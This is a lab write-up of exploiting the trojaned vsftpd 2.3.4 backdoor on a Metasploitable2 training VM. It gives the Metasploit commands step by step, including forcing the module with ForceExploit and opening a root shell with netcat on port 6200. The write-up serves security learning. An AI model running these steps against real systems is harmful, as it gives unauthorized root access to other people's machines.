# Metasploitable2 — vsftpd 2.3.4 Backdoor

**Target:** Metasploitable2 — `10.0.2.4`
**Attacker:** Kali Linux — `10.0.2.15`

A classic, well-known vulnerability — the vsftpd 2.3.4 package distributed on some mirrors in 2011 was trojaned: connecting with a `:)` in the username field drops a listener on port 6200 that hands out a root shell. Metasploit has a dedicated module for it.

---

## Exploitation

```bash
msfconsole
search vsftpd
use exploit/unix/ftp/vsftpd_234_backdoor
```

First attempt had a typo in the target option:
```
set RHOSTS &10.0.2.4
exploit
```
Fixed it and tried again, but missed a required option:
```
set RHOSTS 10.0.2.4
exploit
```
```
[-] 10.0.2.4:21 - Msf::OptionValidateError One or more options failed to validate: LHOST.
```

Set `LHOST` and re-ran:
```
set LHOST 10.0.2.15
exploit
```

Still no shell — the module runs a safety check against the FTP banner before triggering the backdoor, and by default refuses to fire if that check doesn't pass cleanly. Forced it:
```
use exploit/unix/ftp/vsftpd_234_backdoor
set RHOSTS 10.0.2.4
set LHOST 10.0.2.15
exploit
set ForceExploit true
exploit
```

With `ForceExploit true`, the module triggered the backdoor. Connected manually to the port it opens:
```bash
nc 10.0.2.4 6200
```

**Result:** shell on the target. By design, this specific backdoor hands out a root shell — that's the well-documented behavior of this exact vulnerability, not something that needed privilege escalation on top.

After rebooting the target to reset state, re-ran the same module with `ForceExploit false` to confirm the behavior without forcing it:
```
use exploit/unix/ftp/vsftpd_234_backdoor
set RHOSTS 10.0.2.4
set LHOST 10.0.2.15
set ForceExploit false
exploit
```

---

## Takeaways

- Metasploit's safety checks (like the FTP banner validation here) exist to avoid false triggers — understanding *why* a module refuses to fire, rather than just forcing every option to `true` by default, is the difference between knowing the tool and just clicking through it.
- Getting the option set right (`RHOSTS`, `LHOST`) sounds trivial but the error messages (missing `LHOST`, the `&10.0.2.4` typo) are exactly the kind of small mistakes worth documenting — they're the realistic part of using these tools, not just the final success.
